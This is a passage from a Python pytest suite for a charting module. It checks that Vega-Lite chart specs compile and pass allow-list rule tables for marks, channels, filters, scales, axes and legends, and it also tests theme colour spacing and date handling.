        "aggregate": ([{"aggregate": [{"op": "mean", "field": "y", "as": "my"}], "groupby": ["c"]}], {"x": {"field": "c", "type": "nominal"}, "y": {"field": "my", "type": "quantitative"}}),
        "joinaggregate": ([{"joinaggregate": [{"op": "mean", "field": "y", "as": "my"}], "groupby": ["c"]}], {"x": {"field": "c", "type": "nominal"}, "y": {"field": "my", "type": "quantitative"}}),
        "window": ([{"window": [{"op": "mean", "field": "y", "as": "avg_7d"}], "frame": [-2, 0], "sort": [{"field": "d"}]}], {"x": {"field": "d", "type": "temporal"}, "y": {"field": "avg_7d", "type": "quantitative"}}),
        "calculate": ([{"calculate": "datum.y * 2", "as": "y2"}], {"x": {"field": "x", "type": "quantitative"}, "y": {"field": "y2", "type": "quantitative"}}),
        "filter": ([{"filter": {"field": "y", "gte": 6}}], {"x": {"field": "x", "type": "quantitative"}, "y": {"field": "y", "type": "quantitative"}}),
        "bin": ([{"bin": True, "field": "y", "as": ["yb0", "yb1"]}], {"x": {"field": "yb0", "type": "quantitative"}, "y": {"aggregate": "count", "type": "quantitative"}}),
        "timeUnit": ([{"timeUnit": "yearmonthdate", "field": "d", "as": "day"}], {"x": {"field": "day", "type": "temporal"}, "y": {"field": "y", "type": "quantitative"}}),
        "fold": ([{"fold": ["y", "z"], "as": ["k", "v"]}], {"x": {"field": "k", "type": "nominal"}, "y": {"field": "v", "type": "quantitative"}}),
        "lookup": ([{"lookup": "c", "from": {"data": {"name": "z"}, "key": "c", "fields": ["label"]}}], {"x": {"field": "label", "type": "nominal"}, "y": {"field": "y", "type": "quantitative"}}),
        "regression": ([{"regression": "y", "on": "x", "as": ["rx", "ry"]}], {"x": {"field": "rx", "type": "quantitative"}, "y": {"field": "ry", "type": "quantitative"}}),
        "density": ([{"density": "y", "as": ["val", "dens"]}], {"x": {"field": "val", "type": "quantitative"}, "y": {"field": "dens", "type": "quantitative"}}),
    }
    tx_list, enc = tx_map[transform]
    datasets: dict[str, list[dict]] = {"m": rows_m}
    if transform == "lookup" or handles == 2:
        datasets["z"] = rows_z

    if handles == 1:
        vl_spec = resolve_theme(
            {"data": {"name": "m"}, "transform": tx_list, "mark": "point", "encoding": enc},
            "light",
        )
    else:
        vl_spec = resolve_theme(
            {
                "layer": [
                    {"data": {"name": "m"}, "transform": tx_list, "mark": "point", "encoding": enc},
                    {
                        "data": {"name": "z"},
                        "mark": "bar",
                        "encoding": {
                            "x": {"field": "c", "type": "nominal"},
                            "y": {"aggregate": "count", "type": "quantitative"},
                        },
                    },
                ]
            },
            "light",
        )
    vl_spec["datasets"] = datasets
    vg_spec = vlc.vegalite_to_vega(vl_spec, vl_version="6.4")
    check_compiled(vg_spec)


def test_check_compiled_allows_inrange_and_generated_facet_domains():
    assert "inrange" in COMPILED_FUNCTIONS
    vg = {
        "data": [
            {"name": "column_domain"},
            {"name": "row_domain"},
            {"name": "facet_domain"},
            {"name": "concat_0_column_domain"},
        ],
        "signals": [
            {"name": "c", "update": "length(data('column_domain'))"},
            {"name": "r", "update": "length(data('row_domain'))"},
            {"name": "f", "update": "length(data('facet_domain'))"},
            {"name": "cc", "update": "length(data('concat_0_column_domain'))"},
            {"name": "ok", "update": "inrange(datum.y, [1, 10])"},
        ],
    }
    check_compiled(vg)


# ---------------------------------------------------------------- Point 5: rule-table sweep

_SCALE_TYPES = (
    "linear",
    "log",
    "pow",
    "sqrt",
    "symlog",
    "time",
    "ordinal",
    "band",
    "point",
    "quantile",
    "quantize",
    "threshold",
)
_FILTER_OPS = ("valid", "equal", "lt", "lte", "gt", "gte", "oneOf", "range")
_AXIS_OPTION_GROUPS: list[dict[str, object]] = [
    {
        "title": "Units",
        "titleFontSize": 12,
        "titleFontWeight": 600,
        "titlePadding": 4,
        "titleAngle": 0,
        "titleAlign": "center",
        "titleBaseline": "alphabetic",
        "titleLimit": 120,
        "titleAnchor": "middle",
        "orient": "left",
        "format": ",.0f",
        "formatType": "number",
    },
    {
        "labels": True,
        "labelAngle": 0,
        "labelAlign": "right",
        "labelBaseline": "middle",
        "labelFontSize": 11,
        "labelFontWeight": 400,
        "labelLimit": 100,
        "labelOverlap": "parity",
        "labelPadding": 4,
        "labelSeparation": 2,
        "labelBound": True,
        "labelFlush": True,
    },
    {
        "grid": True,
        "gridDash": [2, 2],
        "gridOpacity": 0.5,
        "gridWidth": 1,
        "ticks": True,
        "tickCount": 5,
        "tickMinStep": 0.5,
        "tickSize": 4,
        "tickRound": True,
        "tickExtra": False,
        "tickBand": "center",
        "values": [10, 20],
        "domain": True,
        "domainWidth": 1,
        "domainOpacity": 0.8,
        "offset": 0,
        "minExtent": 10,
        "maxExtent": 80,
        "zindex": 0,
    },
]
_LEGEND_OPTION_GROUPS: list[dict[str, object]] = [
    {
        "title": "Group",
        "orient": "right",
        "direction": "vertical",
        "format": ",.0f",
        "formatType": "number",
        "columns": 1,
        "columnPadding": 8,
        "rowPadding": 4,
        "labelLimit": 100,
        "labelFontSize": 11,
        "labelFontWeight": 400,
        "titleFontSize": 11,
        "titleFontWeight": 600,
        "titleLimit": 100,
        "titlePadding": 4,
    },
    {
        "symbolSize": 80,
        "symbolType": "circle",
        "symbolOpacity": 0.9,
        "symbolStrokeWidth": 1,
        "tickCount": 5,
        "values": ["A", "B"],
        "offset": 4,
        "padding": 4,
        "gradientLength": 120,
        "gradientThickness": 12,
        "zindex": 0,
        "clipHeight": 20,
        "disable": False,
    },
]
_COMPOSITION_OPS = ("layer", "hconcat", "vconcat", "concat", "facet")
_SELECTION_TYPES = ("point", "interval")


def _sweep_cases() -> list[tuple[str, dict]]:
    from analyst.charts.custom_rules import ALLOWED_CHANNELS, ALLOWED_MARKS, TIME_UNITS

    x_t = {"field": "d", "type": "temporal"}
    x_n = {"field": "c", "type": "nominal"}
    y_q = {"field": "y", "type": "quantitative"}
    cases: list[tuple[str, dict]] = []

    # 1. Every allowed mark
    for mk in sorted(ALLOWED_MARKS):
        if mk in ("arc",):
            enc = {"theta": y_q, "color": x_n}
        elif mk in ("errorband", "errorbar"):
            enc = {"x": x_n, "y": y_q}
        elif mk == "text":
            enc = {"x": x_n, "y": y_q, "text": {"field": "c", "type": "nominal"}}
        elif mk == "rect":
            enc = {"x": x_n, "y": {"field": "r", "type": "nominal"}, "color": y_q}
        elif mk == "rule":
            enc = {"x": x_t, "y": y_q}
        else:
            enc = {"x": x_t, "y": y_q}
        cases.append((f"mark:{mk}", {"data": {"name": "m"}, "mark": mk, "encoding": enc}))

    # 2. Every allowed encoding channel
    for ch in sorted(ALLOWED_CHANNELS):
        if ch in ("x", "y"):
            enc = {"x": x_t, "y": y_q}
        elif ch == "x2":
            enc = {"x": x_t, "x2": {"field": "d2"}, "y": y_q}
        elif ch == "y2":
            enc = {"x": x_t, "y": {"field": "lo", "type": "quantitative"}, "y2": {"field": "hi"}}
        elif ch == "xOffset":
            enc = {"x": x_n, "xOffset": {"field": "r"}, "y": y_q}
        elif ch == "yOffset":
            enc = {"y": x_n, "yOffset": {"field": "r"}, "x": y_q}
        elif ch in ("theta", "theta2"):
            enc = {"theta": y_q, "theta2": {"field": "hi"}, "color": x_n}
        elif ch in ("radius", "radius2"):
            enc = {"theta": y_q, "radius": y_q, "radius2": {"field": "lo"}, "color": x_n}
        elif ch == "text":
            enc = {"x": x_n, "y": y_q, "text": {"field": "c", "type": "nominal"}}
        elif ch == "tooltip":
            enc = {"x": x_n, "y": y_q, "tooltip": {"field": "c", "type": "nominal"}}
        elif ch == "detail":
            enc = {"x": x_t, "y": y_q, "detail": {"field": "c"}}
        elif ch == "order":
            enc = {"x": x_t, "y": y_q, "order": {"field": "y"}}
        elif ch == "key":
            enc = {"x": x_n, "y": y_q, "key": {"field": "c"}}
        elif ch in ("row", "column", "facet"):
            enc = {"x": x_t, "y": y_q, ch: {"field": "c", "type": "nominal"}}
        elif ch == "strokeDash":
            enc = {"x": x_t, "y": y_q, "strokeDash": {"field": "c", "type": "nominal"}}
        elif ch == "shape":
            enc = {"x": x_t, "y": y_q, "shape": {"field": "c", "type": "nominal"}}
        elif ch == "angle":
            enc = {"x": x_t, "y": y_q, "angle": y_q}
        else:
            enc = {"x": x_t, "y": y_q, ch: {"field": "c", "type": "nominal"}}
        mk = "arc" if ch in ("theta", "theta2", "radius", "radius2") else ("text" if ch == "text" else ("bar" if ch in ("xOffset", "yOffset") else ("line" if ch in ("strokeDash", "order") else "point")))
        cases.append((f"channel:{ch}", {"data": {"name": "m"}, "mark": mk, "encoding": enc}))

    # 3. Every field predicate operator on number, text, and date
    pred_vals = {
        "number": ("y", {"equal": 10.0, "lt": 20.0, "lte": 20.0, "gt": 10.0, "gte": 10.0, "oneOf": [10.0, 20.0], "range": [10.0, 20.0]}),
        "text": ("c", {"equal": "A", "lt": "B", "lte": "B", "gt": "A", "gte": "A", "oneOf": ["A", "B"], "range": ["A", "B"]}),
        "date": ("d", {"equal": "2025-01-05", "lt": "2025-01-10", "lte": "2025-01-10", "gt": "2025-01-05", "gte": "2025-01-05", "oneOf": ["2025-01-05", "2025-01-10"], "range": ["2025-01-05", "2025-01-10"]}),
    }
    for col_kind, (fld, vmap) in pred_vals.items():
        for op in _FILTER_OPS:
            pred = {"field": fld, "valid": True} if op == "valid" else {"field": fld, op: vmap[op]}
            cases.append((f"filter:{col_kind}:{op}", {"data": {"name": "m"}, "transform": [{"filter": pred}], "mark": "point", "encoding": {"x": x_t, "y": y_q}}))

    # 4. Every scale type
    for sc in _SCALE_TYPES:
        if sc in ("time", "utc"):
            enc = {"x": {"field": "d", "type": "temporal", "scale": {"type": sc}}, "y": y_q}
        elif sc in ("ordinal", "band", "point"):
            enc = {"x": {"field": "c", "type": "nominal", "scale": {"type": sc}}, "y": y_q}
        elif sc in ("quantile", "quantize", "threshold"):
            sc_def: dict[str, object] = {"type": sc}
            if sc == "threshold":
                sc_def["domain"] = [10.0, 20.0]
            enc = {"x": x_n, "y": y_q, "color": {"field": "y", "type": "quantitative", "scale": sc_def}}
        else:
            enc = {"x": x_n, "y": {"field": "y", "type": "quantitative", "scale": {"type": sc}}}
        cases.append((f"scale:{sc}", {"data": {"name": "m"}, "mark": "point", "encoding": enc}))

    # 5. Every timeUnit
    for tu in sorted(TIME_UNITS):
        cases.append((f"timeUnit:{tu}", {"data": {"name": "m"}, "mark": "point", "encoding": {"x": {"field": "d", "type": "temporal", "timeUnit": tu}, "y": y_q}}))

    # 6. Axis option groups
    for idx, opts in enumerate(_AXIS_OPTION_GROUPS):
        y_enc = {"field": "y", "type": "quantitative", "axis": dict(opts)}
        cases.append((f"axis:group{idx}", {"data": {"name": "m"}, "mark": "point", "encoding": {"x": x_t, "y": y_enc}}))

    # 7. Legend option groups
    for idx, opts in enumerate(_LEGEND_OPTION_GROUPS):
        if idx == 0:
            c_enc = {"field": "y", "type": "quantitative", "legend": dict(opts)}
        else:
            c_enc = {"field": "c", "type": "nominal", "legend": dict(opts)}
        cases.append((f"legend:group{idx}", {"data": {"name": "m"}, "mark": "point", "encoding": {"x": x_t, "y": y_q, "color": c_enc}}))

    # 8. Composition operators
    leaf = {"mark": "point", "encoding": {"x": x_t, "y": y_q}}
    for comp in _COMPOSITION_OPS:
        if comp == "facet":
            vega = {"data": {"name": "m"}, "facet": {"column": {"field": "c", "type": "nominal"}}, "spec": leaf}
        elif comp == "concat":
            vega = {"data": {"name": "m"}, "columns": 2, "concat": [leaf, leaf]}
        else:
            vega = {"data": {"name": "m"}, comp: [leaf, leaf]}
        cases.append((f"comp:{comp}", vega))

    # 9. Selection types
    for sel in _SELECTION_TYPES:
        cases.append((
            f"select:{sel}",
            {
                "data": {"name": "m"},
                "params": [{"name": "sel", "select": sel}],
                "mark": "point",
                "encoding": {"x": x_t, "y": y_q, "opacity": {"condition": {"param": "sel", "value": 1}, "value": 0.4}},
            },
        ))

    return cases


def test_compiled_coverage_covers_every_table_entry():
    from analyst.charts.custom_rules import (
        ALLOWED_CHANNELS,
        ALLOWED_MARKS,
        AXIS_TABLE,
        FILTER_FIELD_TABLE,
        LEGEND_TABLE,
        SCALE_TABLE,
        TIME_UNITS,
    )

    names = {name for name, _ in _sweep_cases()}
    assert {f"mark:{m}" for m in ALLOWED_MARKS} <= names
    assert {f"channel:{c}" for c in ALLOWED_CHANNELS} <= names
    assert {f"timeUnit:{t}" for t in TIME_UNITS} <= names
    assert {f"scale:{s}" for s in _SCALE_TYPES} <= names
    # Verify _SCALE_TYPES matches the exact enum in SCALE_TABLE (probe with invalid value).
    scale_type_checker = SCALE_TABLE.fields["type"]
    from analyst.charts.custom_rules import Scope
    dummy = Scope(handles={}, data_name=None, columns=frozenset(), params=frozenset(), match_stated=lambda _: False, allow_float=lambda _: False, string_tokens=frozenset(), is_in_range_iso_date=lambda _: False, check_enc_item=lambda *a: None, check_filter=lambda *a: None)
    with pytest.raises(InvalidRequestError):
        scale_type_checker("__bogus__", dummy, "scale.type")
    for s in _SCALE_TYPES:
        scale_type_checker(s, dummy, "scale.type")
    assert set(_FILTER_OPS) == set(FILTER_FIELD_TABLE.fields) - {"field", "timeUnit"}
    assert set().union(*_AXIS_OPTION_GROUPS) == set(AXIS_TABLE.fields)
    assert set().union(*_LEGEND_OPTION_GROUPS) == set(LEGEND_TABLE.fields)
    assert {f"comp:{c}" for c in _COMPOSITION_OPS} <= names
    assert {f"select:{s}" for s in _SELECTION_TYPES} <= names


@pytest.fixture(scope="module")
def _sweep_env(tmp_path_factory):
    from datetime import date, timedelta

    import pyarrow as pa

    from analyst.data.results import ResultStore

    store = ResultStore(tmp_path_factory.mktemp("sweep"))
    ds = [date(2025, 1, 1) + timedelta(i * 4) for i in range(6)]
    d2 = [d + timedelta(2) for d in ds]
    tbl = pa.table({
        "d": pa.array(ds, type=pa.date32()),
        "d2": pa.array(d2, type=pa.date32()),
        "y": [10.0, 12.0, 15.0, 18.0, 20.0, 25.0],
        "lo": [8.0, 10.0, 13.0, 16.0, 18.0, 23.0],
        "hi": [12.0, 14.0, 17.0, 20.0, 22.0, 27.0],
        "c": ["A", "B", "A", "B", "A", "B"],
        "r": ["P", "P", "Q", "Q", "P", "Q"],
    })
    h = store.save(tbl, produced_by="query_metrics", source="sweep", governed=True, elapsed_s=0.0).handle_id
    return store, h


@pytest.mark.parametrize(("name", "vega"), _sweep_cases(), ids=[n for n, _ in _sweep_cases()])
def test_compiled_coverage_all_rule_tables(name: str, vega: dict, _sweep_env):
    import vl_convert as vlc

    from analyst.charts.custom import CustomChart, validate_custom
    from analyst.charts.payload import build_custom_datasets, custom_date_columns

    store, h = _sweep_env
    chart = CustomChart(title="Sweep", data={"m": h}, vega=vega)
    validate_custom(chart, store)
    dcols = custom_date_columns(chart, store)
    prepared = prepare_dates(chart.vega, dcols)
    themed = resolve_theme(prepared, "light")
    themed["datasets"] = build_custom_datasets(chart, store, date_cols=dcols)
    vg_spec = vlc.vegalite_to_vega(themed, vl_version="6.4")
    check_compiled(vg_spec, allow_predicted=False)


# ---------------------------------------------------------------- fix round 5


def _cie76(c1: str, c2: str) -> float:
    def rgb(hx: str) -> tuple[float, float, float]:
        h = hx.lstrip("#")
        return (int(h[0:2], 16) / 255.0, int(h[2:4], 16) / 255.0, int(h[4:6], 16) / 255.0)

    def lab(hx: str) -> tuple[float, float, float]:
        r, g, b = rgb(hx)

        def lin(c: float) -> float:
            return c / 12.92 if c <= 0.04045 else ((c + 0.055) / 1.055) ** 2.4

        r, g, b = lin(r), lin(g), lin(b)
        x = 0.4124564 * r + 0.3575761 * g + 0.1804375 * b
        y = 0.2126729 * r + 0.7151522 * g + 0.0721750 * b
        z = 0.0193339 * r + 0.1191920 * g + 0.9503041 * b

        def f(t: float) -> float:
            return t ** (1 / 3) if t > 0.008856 else 7.787 * t + 16 / 116

        fx, fy, fz = f(x / 0.95047), f(y / 1.0), f(z / 1.08883)
        return (116 * fy - 16, 500 * (fx - fy), 200 * (fy - fz))

    l1, l2 = lab(c1), lab(c2)
    return sum((a - b) ** 2 for a, b in zip(l1, l2, strict=True)) ** 0.5


def test_ordinal_ramp_same_positions_and_spread_colors():
    from analyst.charts.theme import _spread_ordinal_colors

    light = theme_config("light")["range"]
    night = theme_config("night")["range"]
    assert len(light["ordinal"]) == len(night["ordinal"]) == 6
    # Same ramp positions in both themes (both are the same tail of their 9-stop ramp).
    assert light["ordinal"] == light["ramp"][len(light["ramp"]) - len(light["ordinal"]) :]
    assert night["ordinal"] == night["ramp"][len(night["ramp"]) - len(night["ordinal"]) :]
    for ordinal in (light["ordinal"], night["ordinal"]):
        cols2 = _spread_ordinal_colors(ordinal, 2)
        assert cols2 == [ordinal[0], ordinal[-1]]
        for count in (2, 3, 4):
            cols = _spread_ordinal_colors(ordinal, count)
            assert len(cols) == count
            assert cols[0] == ordinal[0] and cols[-1] == ordinal[-1]
            for a, b in itertools.pairwise(cols):
                assert _cie76(a, b) >= 15.0, (count, a, b, _cie76(a, b))


def test_prepare_dates_text_tooltip_ordinal_and_untyped_xy():
    spec = {
        "data": {"name": "m"},
        "mark": "point",
        "encoding": {
            "x": {"field": "d"},
            "y": {"field": "d"},
            "text": {"field": "d", "type": "ordinal"},
            "tooltip": [{"field": "d", "type": "ordinal"}],
        },
    }
    out = prepare_dates(spec, {"m": {"d": False}})
    assert out["encoding"]["x"]["type"] == "temporal"
    assert out["encoding"]["y"]["type"] == "temporal"
    assert out["encoding"]["text"]["formatType"] == "time"
    assert out["encoding"]["text"]["format"] == "%Y-%m-%d"
    assert out["encoding"]["tooltip"][0]["formatType"] == "time"
    assert out["encoding"]["tooltip"][0]["format"] == "%Y-%m-%d"


def test_prepare_dates_calculate_copy_keeps_date_and_overwrite_drops_it():
    copied = {
        "data": {"name": "m"},
        "transform": [
            {"calculate": "datum.d", "as": "dd"},
            {"filter": {"field": "dd", "gte": "2025-01-05"}},
        ],
        "mark": "point",
        "encoding": {"x": {"field": "dd", "type": "temporal"}, "y": {"field": "y", "type": "quantitative"}},
    }
    out_copy = prepare_dates(copied, {"m": {"d": False}})
    assert out_copy["transform"][1]["filter"] == {
        "field": "dd",
        "timeUnit": "yearmonthdate",
        "gte": "2025-01-05T00:00:00",
    }

    overwritten = {
        "data": {"name": "m"},
        "transform": [
            {"calculate": "year(datum.d)", "as": "d"},
            {"filter": {"field": "d", "gte": "2025-01-05"}},
        ],
        "mark": "point",
        "encoding": {"x": {"field": "d", "type": "ordinal"}, "y": {"field": "y", "type": "quantitative"}},
    }
    out_over = prepare_dates(overwritten, {"m": {"d": False}})
    assert out_over["transform"][1]["filter"] == {"field": "d", "gte": "2025-01-05"}
    assert "labelExpr" not in out_over["encoding"]["x"].get("axis", {})
